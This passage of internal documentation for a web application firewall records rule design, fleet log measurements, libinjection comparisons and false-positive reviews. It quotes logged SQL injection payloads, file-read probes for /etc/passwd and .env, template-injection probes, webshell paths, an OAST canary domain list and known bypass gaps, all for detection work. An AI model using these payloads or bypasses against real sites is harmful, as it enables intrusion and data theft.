  `prev_url=…gad_campaignid={{27084*27084}}` (282 on one store on titan, 43
  addresses), Supsystic contact form `first_name={{41540*41887}}`,
  PhpRegexScanner's `{{1.3591409142295225*2.0}}` glued to a filter value, and
  the WordPress sidebar probe `echo CALC42_$((6*7))` (answered 200 on virgo
  and speedhost).
- Vite dev-server file reads (`/@fs/etc/passwd`, `/@fsC:/Windows/win.ini`,
  `/@fs/.env`, `/@id/__vite-browser-external:…`; CVE-2025-30208 and
  successors): 187 answered 200 on speedhost (WordPress soft 404s).
- an absolute file with no `../`: `DownloadFileHandler.ashx?file=C:\Windows\win.ini`
  (Go-http-client, on every node; 38 answered 200 on speedhost),
  `template=/etc/passwd`, `language=/etc/passwd`, `url=file:///etc/passwd`.
  103 / 304 confirm a traversal by its `../`, so none of these was one.
- User-Agents rule 201 does not name: `Mozlila/5.0 (… Bulid/NRD90M …) …
  Moblie Safari`, the webshell hunt for `/images/images/cache.php`,
  `/cgi-bin/…/cache.php`, `/moddofuns.php`, `/filefuns.php` on every node;
  `nemesiis-bulk/3.0 (CVE-…)`, `bissa-nemesiis/1.0`, `nemesiis-go/1.0`
  (ASP.NET `/(X(A))/…` and `a"b.aspx` probes); `PhpRegexScanner/1.0`.

**Measured.** The final shapes, as a Python mirror, over every edge access
log the 8 nodes kept (live and rotated):

| rule:tag | matches | answered by the origin | addresses | legitimate |
|---|---|---|---|---|
| 335 `OAST` | 1 820 | 1 729 | ~1 500 | 0 |
| 335 `SSTI_ARITH` | 357 | 304 | ~70 | 0 |
| 335 `LFI_ABS` | 421 | 112 | ~210 | 0 |
| 335 `VITE_FS` | 1 066 | 205 | ~100 | 0 |
| 336 `UA_MOZLILA` | 79 209 | 20 537 | ~940 | 0 |
| 336 `UA_NEMESIIS` | 5 127 | 591 | ~700 | 0 |
| 336 `UA_PHPREGEXSCANNER` | 434 | 113 | ~190 | 0 |

(Addresses are summed per node.) BlazeHTTP corpus (`make waf-corpus`): 335
caught 8 attacks and 0 of 33 219 benign samples (336 reads only the
User-Agent, which the corpus does not vary). `Mozlila/` loaded at most 4 static files per
node in three days: it is not a browser. `Bulid/` was measured and dropped:
real Huawei browsers send `Bulid/HUAWEI…` and load pages and their assets
like people (2 298 static files on titan alone).

**What it matches.** 335 (path + query):
- `VITE_FS`: `/@fs/` anywhere in the path, `/@fs<drive>:`, or a path that
  starts `/@id/__vite`. A handle such as `/@fsociety` or `/@john/…` is not
  one.
- `OAST`: one of `bxss.me`, `oast.{pro,live,site,online,fun,me}`,
  `interact.sh`, `interactsh.com`, `burpcollaborator.net`, `oastify.com`,
  `dnslog.cn`, `ceye.io`, `requestrepo.com`, `pingb.in`, `xss.ht`, not run
  into a longer label on either side (`notbxss.me`, `interact.shop` are not
  canaries).
- `SSTI_ARITH`: `{{N*N}}`, `{{N*'N'}}`, `${N*N}`, `#{N*N}`, `<%= N*N %>`,
  `$((N*N))` with two numbers. An unexpanded tag that multiplies no two
  numbers (`{{site_source_name}}`, `{{qty*2}}`) is not one.
- `LFI_ABS`: in the query alone, `/etc/passwd`, `/etc/shadow`,
  `/proc/self/environ|cmdline` or `[c:]\windows\win.ini` right after `=`,
  `&`, `,`, `;`, a space or `file://`. `/var/www/etc/passwd` and
  `/etc/passwd-guide` are not.

336: the lowercased User-Agent contains `mozlila/`,
`nemesiis` or `phpregexscanner`.

**Cost.** Plain finds; each canary suffix is looked at no more than 16 times
per request, and the `file://` check reads a 16-byte window. The test pins
adversarial inputs (thousands of near-canaries, unclosed `{{`, `//etc/passwd`
runs) to well under a second for five rounds.

**Mode.** 336 and 335's `VITE_FS` / `LFI_ABS` are `block` since 2026-12-29, bans
held (~12,900 and ~1,400 distinct requests in the kept logs, no visitor); they were
`challenge_v2` since 2026-12-22, after 24 h logonly on the 8 nodes with 0
legitimate hits: `VITE_FS` 566, `LFI_ABS` 31, `Mozlila/` 1 924, `nemesiis` 83
(`PhpRegexScanner` 12, all behind 334). 335's `OAST` (369 hits) and
`SSTI_ARITH` (137) stay `logonly` at ANY mode (`modes` in
`configs/cfm-waf.rules`): a scanner leaves those markers in links (a filter, a
`prev_url`) that a real crawler then follows, and 136 of the 137
`SSTI_ARITH` hits were Meta's crawler on one shop. `LFI_ABS` is read before
them, so a marker next to a file read does not take its block away. The bans
stay held: part of it comes through the same residential-proxy pool as the
SQLi of rule 334.

**Where 334, 335 and 336 run.** At `::done::`, after every other rule. They
block; on a node that keeps one at a challenge, the first hit of a tier owns the headline, and for a client that already solved a
challenge the headline's family decides: a high-risk one (`WAF_WEBSHELL`,
`WAF_BACKDOOR`, …) is refused, the rest is only logged. These three families
are not high-risk, so recorded earlier they would have turned a webshell-path
hit on the same request from a refusal into a log line. Behind a block they
are listed in `also_rule_ids`.

**Not covered:** a canary host written as an IP or a private OAST server, a
template expression that is not a product of two numbers, an absolute file
in a POST body. Tests: cfm-edge's `modules/cfm_waf/tests/query.rs`, and
`scripts/tests/cfm_waf_engine_alone_test.lua` for the tiers.

### Cloudflare with no client (337) — `WAF_CF_NOCLIENT`, `logonly`

**Why (fleet scan, 2026-12-15..21, 8 nodes).** A site proxied by Cloudflare
names its visitor in `CF-Connecting-IP`; the realip module then makes that
the client. A Cloudflare **Worker's own subrequest** (anyone's Worker,
fetching any host directly) arrives from a Cloudflare address with **no**
such header, or with the Workers placeholder `2a06:98c0:3600::103`. The scan
found ~94 400 requests of the first kind and ~14 600 of the second, from up
to ~6 300 Cloudflare addresses per node and aimed at 700–6 200 vhosts per
node, with random browser User-Agents, growing (one node ~3k/day to 12.4k on
2026-12-21). About 65% asked for `/.git/HEAD` / `/.git/config` (rule 104 has
blocked them since 2026-12-21), ~4 200 for `/wp-admin/install.php?step=1`
with the URL as the User-Agent. Mixed in: real services hosted on Workers
(feed readers, uptime monitors, mail image proxies, SSL checkers). Nothing
can ban the source: it is a Cloudflare address (the sink refuses a
trusted-proxy ban, `ignored_trusted_proxy`, and the edge ban store would
take every visitor of every Cloudflare site with it), and a per-IP counter
dilutes across thousands of them. So the WAF's 403 is what is left, and
337 measures first.

**What it matches.** At `::done::`, last, after every rule:
- `NOCLIENT`: the TCP peer is in the edge's trusted-proxy ranges and realip
  named no client (no `CF-Connecting-IP`, or a value it would not take);
- `WORKER`: realip took the client from the header (the peer is trusted)
  and it is the placeholder `2a06:98c0:3600::103`;
- `CF_CLIENT`: the same, and the client named is another Cloudflare address;
- `:CFW` appended when the request also carries a `CF-Worker` header (the
  Cloudflare zone running the Worker; never its value in the tag).

The Cloudflare ranges are **the edge's own** `/etc/cfm-edge/trusted_proxies.conf`
(`set_real_ip_from` lines, `cfm_selfip.is_trusted_proxy`, re-read every 60 s),
never a second list. An unreadable or empty file is unknown: no hit. A
direct client sending its own `CF-Connecting-IP` / `CF-Worker` is never a
hit (realip did not trust its peer).

**Placement.** Recorded last, so behind a block (the `.git` probes, 104) it
rides `also_rule_ids`, and it is the headline (and the push) only when
nothing else hit. When it is the only rule that matched (or with 531), the request is pushed and
logged but served as a clean one (`cfm.lua`: no logonly `X-CFM-Action`, the
Site Cache micro tier stays open): it says who sent the request, not what it
carries, and the micro cache is what absorbs the scan's `/` fetches and the
Worker-hosted feed readers. A vhost exclude of 337 and a site owner's WAF switch
(`critical_only`) drop it like any rule.

**CF-Worker, logged.** The edge access log carries `cfw="$http_cf_worker"`
(the last field; as sent, so trust it only when `peer=` is a Cloudflare
address), and when 337 matched the WAF push carries `cf_worker`, which the
daemon keeps only as a hostname (`[a-z0-9._-]`, at most 253 bytes) in
`cfm.waf.log` and the `waf_trigger` history payload. It is what an abuse
report to Cloudflare names.

**Reading it.** `waf_rule_detail` 337 / `security_activity rule=337`
(headline) and `also_matches` (behind 104 and others); the access log for
the whole volume (`peer=` Cloudflare, `cf=""` or the placeholder, `cfw=`).
Before anything stricter (a challenge on `NOCLIENT` for HTML pages would hit
the Worker-hosted feed readers and monitors), measure which `cfw=` zones and
paths the legitimate share uses.

### SQLi gaps, 2026-11-18 (rules 301, 309, 319, 332)

**Why.** libinjection 4.0.2 was run over the query strings of ~8 days of
edge access logs on all 8 nodes (~96 M requests with a query): of its 2 057
hits, ~1 590 CFM already blocked or challenged; of the 463 that reached the
origin, ~200 were attacks and ~170 legitimate traffic it would have broken
(Jetpack's `token`, WooCommerce `;` filters, customers' search boxes). So
libinjection was not adopted then (`docs/ROADMAP.md` §1; re-measured per value
2026-12-19, "libinjection, re-measured" below); the attacks it caught
fell into a few shapes, each measured on its own over the same logs (8 nodes,
8 days): every match was an attack, none a legitimate request.

**Path and query only.** Every change below applies to the path + query
surface; the args+body surface is read exactly as before. A JSON or
minified-code body is one line, and its first `--` (`var(--wp--preset…)` in
every Gutenberg save) hides the rest of it from 301/309/319. Reading that
rest would put whole posts in front of block-tier, autoblock-armed rules,
and bodies are not in the access logs, so it cannot be measured. A `--` in a
body therefore still hides what follows it there (a known residual).

**What changed:**
- **`strip_sql_comments_query`** (`cfm_waf_util.lua`, the path + query strip
  of 301 / 309 / 319; the body keeps `strip_sql_comments`):
  - A comment ends at its parameter's `&`, and a `--` in the path at the `?`.
    A `--` used to strip to the end of the whole scan string, so
    `?x=--&id=1'+union+select+1,2,3` and `/index.php/--?id=1' union…` (PHP's
    PATH_INFO) read as clean (a bypass of the 301 block; the same for a `/*`
    in one parameter and its `*/` in a later one).
  - The scan string is decoded, so a delimiter may sit inside one parameter
    (`id=1'/*%26*/union select`): with a comment and a delimiter, the strip
    returns the per-part reading AND the whole-string one.
  - A MySQL / MariaDB executable comment `/*!NNNNN…*/` (`/*M!…*/`) keeps its
    content, which the server runs: `catid=0' /*!11110procedure*/
    /*!11110analyse*/ (/*!11110extractvalue*/(…` lost the very
    `extractvalue(` 309 looks for (several sites per node in the 8 days).
  - A `--` comment that ends a part leaves ` --` behind, so a detector can
    see that a comment closed the value; one the next line continues after
    (`1'--\nunion select`) is dropped whole, as before.
- **301 shapes, query only** (`detect_sqli_probe`): `' order by 3--` / `#`
  (after a value break: digit, quote, paren); `procedure analyse(` after a
  value break; the same-word tautology `') and ('x'='x`, `" or "a"="a`
  (`and` / `or` as whole words); `1 and 1=1` ending its parameter or
  followed by SQL punctuation; `utl_inaddr.get_host_address(` (Oracle).
- **332 tag `VAR_DUMP_MD5`** (332 reads the query only): the scanners'
  PHP-eval probe `${@var_dump(md5(631881373))};`, which calls no sink.

All ride families already armed at block (`WAF_SQLI`, `WAF_SQLI_LEXICAL`,
`WAF_RCE`), so they ban at threshold 1. That is deliberate: the fleet read
found only scanners.

**Fleet replay (before merge):** the deployed Lua and this change were run
side by side, with luajit on each node, over every request of the last 8
days whose path or query held a comment, a quote or one of the new shapes:
~2.96 M requests on the 8 nodes. 712 got a different 301 / 309 / 319 answer
(earth 161, titan 165, orion 204, virgo 95, qualityweb 76, mars 5, speedhost
5, rigel 1), and every one was an attack: the Joomla `com_streetguess`
`/*!11110procedure analyse*/` sweep, sqlmap campaigns (`') AND ('x'='x'
AND EXTRACTVALUE(…`, `ORDER BY 1-- -`, `UNION ALL SELECT`), Oracle
`utl_inaddr.get_host_address(` probes, a PhocaCart blind probe. No
legitimate request changed. Check of the replay itself: wherever it said the
deployed Lua blocks at 301, the log says `cfm_block`.

**Second replay, after the review fixes:** the same run over ~2.97 M
requests, now also timing every request on both versions. The same 712
requests changed, all attacks. No regression (no request the deployed Lua
caught at 301/309/319 that this change misses), no error. CPU: the SQLi part
cost ~2.3x the deployed one on average (tens of µs), from the new probe
patterns running on every query. Each now runs only once a plain find has
seen its keyword, which brings it back to the deployed cost (WooCommerce
filter URLs: 17 µs deployed, 17 µs now). The slowest requests were attack
payloads at 1-2 ms on both versions.

**Corpus** (`make waf-corpus --baseline`): 2 more attacks blocked at 301, no
benign sample changed. (A draft that also changed the body caught 11; the
other 9 were DVWA SQLi in POST bodies, given up with the body change.) One
white sample made the first `and 1=1` draft fire (`msg=1 and 1=1 is a very
basic mathematical operation`), hence the "ends the parameter" condition.

**Adversarial review (before merge).** An independent review replayed
~100 hand-picked query strings against main and this branch and found:
- **A CPU DoS, fixed:** the first `--` strip was a `%-%-[^\n]*\n` gsub, O(n²)
  on a run of dashes with no newline (8 KB of `-` cost ~0.5 s of worker CPU,
  1.6 s with the path). It is now a single pass of plain finds (7.5 ms, as on
  main), with a 64 KB guard in the strip test.
- **Bypasses, fixed:** a space added after the `/*!…*/` content split
  `union/*!all*/select` and `extractvalue/*!*/(`, which main caught. An empty
  executable comment is removed again, and a non-empty one gets two readings
  (with a space on each side, and glued).
- **The tautology** had no value-break gate, although its comment said so. It
  has one now. **332** needs 5+ digits (the scanners' random number), so a PHP
  forum search for `var_dump(md5(123))` passes.

**Residual:** SQL typed into a search box can still trip the new shapes
(`?s=top 10 order by 2--`, `?q=… where 1 and 1=1;`, `?s=SQL "procedure
analyse()"`). The 8-day replay found no such request on the fleet. A `--` in
a body still hides what follows it there; `' and 1=1
or …` followed by more words (it reads like that prose); `'nvOpzp; AND 1=1 OR
(<'">…` (a `;` before `and` is not a value break here). Tests:
`scripts/tests/cfm_waf_sqli_gaps_test.lua`,
`scripts/tests/cfm_waf_sqlcomment_query_strip_test.lua` (the body strip
stays pinned by `cfm_waf_sqlcomment_strip_test.lua`).

### libinjection, re-measured 2026-12-19

**Why.** The 2026-11-18 run ("SQLi gaps" above) counted ~170 legitimate
requests libinjection would have broken, but never read them, and its
scripts and results were lost with the session that ran it. The "no" in
`docs/ROADMAP.md` §1 rested on that number alone.

**How.** libinjection v4.0.3 (commit `40946c5c`, built on each node from
GitHub, not vendored) ran over every edge access log the 8 nodes still
held: 16–19 Dec, about 2.5 days, 49.3 M requests with a query and 74.8 M
parameters. Each request was checked in two ways:
- **per value** (`v:`): each parameter decoded as PHP reads it (`+` is a
  space, `%XX` decoded), which is what a rule would see;
- **whole query** (`q:`): the decoded query string as one input. This was
  probably the 2026-11-18 method.

A hit is `O` when the request reached the origin (an upstream status is
logged) and `E` when the edge answered it (a WAF block, a challenge, a
ban). Only counts, parameter names, libinjection fingerprints and value
shapes left the nodes. The scripts are in
`scripts/waf_corpus/libinjection_scan/` (`run.sh` says how to run them).

**Whole query: almost all of the "false positives".** `q:xss` fired on
20,000+ ordinary requests that reached the origin (orion 4,766, earth 8,930,
mars 6,708, …). Its XSS detector reads `name=value` as an HTML attribute, so
a parameter named `filter`, `sort`, `order` or `limit` (an OpenCart listing,
a forum, a search page) is a "dangerous attribute". This is an artefact of
feeding it a query string. It says nothing about the values.

**Per value, reached the origin: 595 hits**, classified by hand from their
shapes and fingerprints. A hit is one flagged parameter, not one request: a
probe often trips several parameters of the same request (`option`, `view`,
`itemid`, `id`), while each legitimate hit below is about one request.

| | hits | what |
|---|---|---|
| CFM's own endpoints (`/__cfm_verify`, `/__cfm_challenge`) | 213 | the PoW answer `p` / `s` (`123--abc`, fingerprint `1c`) and probes of `next` / `c` / `m`; the daemon answers these, nothing to protect |
| fingerprint `1c` (a number, then `--`) | 30 | all legitimate: `utm_content` with `--` (17), a slug `newsid` (4), an admin `filter_model` `1.2-3---4` (7), a search `123--` (2) |
| fingerprint `n)on)` | 60 | a `token` of Jetpack's form (57 on one site's `/xmlrpc.php`, 3 on another site's `/`) |
| a cPanel `/cpsess…/` path | 1 | phpMyAdmin's `sql_query` |
| other legitimate, SQLi | 17 | WooCommerce `_category=a-b;c-d;e-f` (13, fingerprint `n;En;`, 13 clients), search boxes (4) |
| XSS | 13 | malformed URLs with HTML in a parameter (10), attacks (3) |
| **SQLi attacks CFM let through** | **261** | mostly a **bareword before `UNION ALL SELECT`** (`?lang=xyz union all select …`, fingerprints `nUEsc` / `nUEvc` / `nUEf(`: no quote, paren or number before `union`, close to the deliberate miss listed under rule 319's "Not covered", which avoids noun-phrase false hits) and Joomla-style boolean probes in `option` / `view` / `itemid` / `id` (`son),`, `n&1o(` …), in any parameter: `filter_size`, `srsltid`, `add-to-cart`, `room_type` |

For scale: per value, the edge already answered 12,774 libinjection hits
itself (`E`). So the 261 are about 2 % more attacks, in 2.5 days, on 8
nodes. Per value, XSS added almost nothing: 13 hits that reached the origin,
3 of them an attack.

**With four excludes** (skip `/__cfm_*` and `/cpsess…/` paths; ignore the
fingerprints `1c` and `n)on)`), per-value SQLi leaves **261 attack hits
(about 50 client and path pairs) against 17 legitimate requests**
(WooCommerce's `;` filter, search boxes) in 2.5 days fleet-wide. No `E` hit carried an excluded fingerprint,
so the excludes lost no attack the edge already saw.

**Limits.**
- 2.5 days, not the 8 of November.
- `O` / `E` is read from the access log. A request the WAF logged as
  logonly and let through counts as `O`.
- The bot / browser split is a UA regex.
- The classification is by hand, from shapes, not from the values.
- A hit counts a flagged parameter, not a request (above).
- The first `extract.awk` read a field from anywhere in the line, so a
  client's `CF-Connecting-IP` could plant a fake `host=` / `uri=`; it now
  reads fields only outside quoted values. No row of the 2.5 days carries
  such an address, so the counts above stand.

What it changes: `docs/ROADMAP.md` §1.

### libinjection, replayed against today's rules (2026-12-22)

**Why.** The 261 missed attacks above were counted before rule 334, which was
written for their most common shape. `scripts/waf_corpus/libinjection_scan/replay.sh`
scans a node's kept access logs (SQLi, per value) and sends every flagged
request that had reached the origin through the Lua WAF the node runs now, so
a rule added since counts.

**Result.** 8 nodes, 3 to 7 days of logs each, 49.4 M requests with a query,
75.7 M values: 12,785 flagged, 612 of them at the origin, 391 after the four
excludes above. Today's rules challenge or block 348. The 43 left:

| | values | requests |
|---|---|---|
| attacks (7 clients, 8 client and path pairs) | 20 | 13 |
| ordinary (a WooCommerce `_category`, a booking form, a media link) | 10 | 10 |
| one client, the same `and sleep (…)` query on all 8 node hostnames (most likely a test of rule 334) | 13 | 13 |

So libinjection would add little now, at nearly one ordinary request per
attack. What it would add, as candidate shapes for rule 334, measured for
false positives the same day with `scripts/waf_corpus/sqli_shape_candidates.lua`
on the same nodes' logs and on 27,877 ordinary corpus values (under 6 KB).
Every hit that rules 301, 309, 319 and 334 miss was read (values masked): all
were attacks, and none of the ordinary values matched. One request of each
shape also passes the whole WAF as of 2026-12-22, 335, 336 and 10043 included.

| shape | missed by those rules: at the origin / a 403 for another reason | |
|---|---|---|
| `(case when (9=9)` | 4 / 55 | candidate |
| `concat(0x…` | 3 / 1 | candidate |
| `union select 'a'\|\|…`, `union select concat(0x..,(9*9),..)` | 2 / 0 | candidate: rule 334 left it out by omission (its operand closers have no `\|\|`, no nested parentheses) |
| `(select 9*9)` | 1 / 0 | candidate |
| `; and 9=9` | 3 / 0 | left out on purpose: `;` is no value break |
| `order by 9--` | 2 / 130 | left out on purpose: SQL typed in a search box looks the same (`?s=top 10 order by 2--`) |

**Decision (operator, 2026-12-22): rule 334 stays as it is**, the four
candidates included. They would have caught 9 requests that reached a site.

One request can hit two shapes. The looser forms do hit ordinary text ("in
which case when", "credit union selected", a crawler's `'.concat(x,'` from a
page's JS), so the closed forms matter. Not measured: request bodies, and
anything older than the logs kept.

**Not covered.** The replay has no per-vhost excludes, headers or bodies: 84 of
the 348 are blocks on one vhost whose WAF is excluded, so there they still
pass. One node's log held NUL bytes; the scan now reads such a file whole
(`grep -a`), where `run.sh` stopped at the first one and reported no error.

### libinjection, the week's end (2026-12-24)

**The week.** The scan of 2026-12-19, continued to 2026-12-24 (about 8 days
of logs, 8 nodes, SQLi per value, after the four excludes): 1,571 flagged
values reached the origin, in 220 host, path and client triples. The edge had
answered 29,666 others. **27 of the 1,571 look ordinary** (by shape, not by value):

| parameter | fingerprint | values | what |
|---|---|---|---|
| `_category` | `n;En;` | 16 | WooCommerce's `;` filter |
| `ust` | `1n(f(` | 5 | a signed media URL (`/Rets/GetRetsMedia.ashx`), new |
| `s`, `searchstr` | `n&nkf`, `1)o1` | 4 | search boxes |
| `katalima` | `no(no` | 2 | a booking form, new |

One more is unclear (`fields`, `E1)kn`). Neither new shape needs a fifth
exclude: nothing runs libinjection.

**Against today's rules**, over the logs still kept (4 to 8 days, 53.8 M
requests with a query), each flagged request sent through the Lua WAF its
node runs. Requests, not values, that reached a site:

| | requests |
|---|---|
| flagged by libinjection | 660 |
| another rule challenges or blocks it | 442, all on titan (see below) |
| only rule 334 does | 176 |
| **no rule does** | **42**: 17 attacks, 13 the `and sleep (…)` test query of the last section, 11 ordinary, 1 unclear |
| missed by libinjection, caught by rule 334 | 77 |

Outside titan, no request that rule 334 matches has reached a site since
2026-12-22, the day it went to `challenge_v2`. So the result of 2026-12-22
stands: libinjection would add 17 attack requests and 11 ordinary ones, and
rule 334 finds more that libinjection misses than the reverse.

**The 442 are not a rule gap.** They are requests rules 301, 309 and 319
block. One titan vhost has a whole-WAF exclude (since 2026-03-26), and of the
SQL-shaped requests that reached a site there on 23 and 24 December, 389 of
393 were on it. The other four were `order by 9--` in a parameter, the shape
left out on purpose above.

**Limits.** As above (no headers, bodies or per-vhost excludes in the
replay). Rule 334's matches were counted, not read again for false positives.

### FP review — rule 101 (`WAF_TRAVERSAL`), 2026-09-05

Six servers, 7 days: **11 507 hits**, ~2 300 IPs, **0 from Greece**, >95 %
Google Cloud; a 200-row sample was 200/200 scanner payloads (Vite
`/@fs/..%252f…/.env`, Astro `/_image?href=/../../../.env`; 168/200 target
`.env`), and every minority-country row was a scanner too. **0 FP.** The panel
ports enforce block-tier hits only (`PANEL_WAF_MODE = enforce`), so the
promotion denies there too; their section showed 0 hits (`waf_fp_hunt` is the
panel-side watch).

**Decision:** 101 promoted `challenge` → `block`. The `WAF_TRAVERSAL`
autoblock family is **held at 0** (`TRAVERSAL = 0`, in code and
`detectors.conf`): at threshold 1 this volume is ~330 six-hour bans and alerts
a day; arming is the operator's `TRAVERSAL = 1` (`DRY_RUN = 1` to preview). A
string-mode pin of `rule_traversal` in `/etc/cfm/*` is kept; a legacy boolean
`rule_traversal = true` follows the new default (blocks). With
`rule_traversal = "challenge"`, a request that also trips an earlier
challenge-tier rule is logged under that rule (first hit wins among equals).

### FP review — SQLi families, 2026-07

Six servers, `cfm.waf.log`:
- `WAF_SQLI` (301): 24 hits, 24/24 true positives (time-based, union and
  error-based SQLi against WP plugins, PrestaShop, Fuel CMS, a custom login).
  Promoted `challenge` → `block`.
- `WAF_SQLI_LEXICAL` (309): 188 hits, 188/188 true positives, dominated by a
  distributed error-based sqlmap campaign (`extractvalue(…CONCAT(0x7e…ELT…FLOOR(RAND()))`
  with case randomisation and `/**/`) that 301's DBMS-unique tier would have
  missed. Promoted `logonly` → `challenge`, then `block` on 2026-08-23 after a
  wider fleet burn-in.
- `WAF_SUPERGLOBAL` (318): 0 hits then; now `challenge_v2` (a WHMCS logout
  probe was the only 30-day hit).

**Residual risk:** 309 on an `admin-ajax` **POST** could break a plugin whose
XHR body carries a word-colliding token. None seen; if one appears, exclude
309 for that vhost or trim the token from `SQLI_LEXICAL_TOKENS`.

**Re-run this pass** for any family: grep `cfm.waf.log` per reason, group by
`host`+`uri`, classify each as legitimate app (FP) or attack (TP); promote
only on a clean window.

## Known gaps

- **Tokenizer-level SQLi / XSS evasions** (HTML5 mutation XSS, SQLi with no
  fixed token) slip past the substring detectors. libinjection, checked per
  value, catches some of them: 261 SQLi attack hits the edge let through in
  2.5 days against 17 legitimate requests before rule 334, 13 attack requests
  against 10 with it ("libinjection, replayed against today's rules";
  `docs/ROADMAP.md` §1). So a shape that passes gets its own measured rule.
- **A rule after a short-circuiting `block`** is never evaluated on that
  request, so it never appears in `also_rule_ids` (cost design; see the
  autoblock decision record).
- **Not every detector has a `rule_*` CFG key**, so not every one can be
  switched off per node from `cfm_waf_config.lua`.
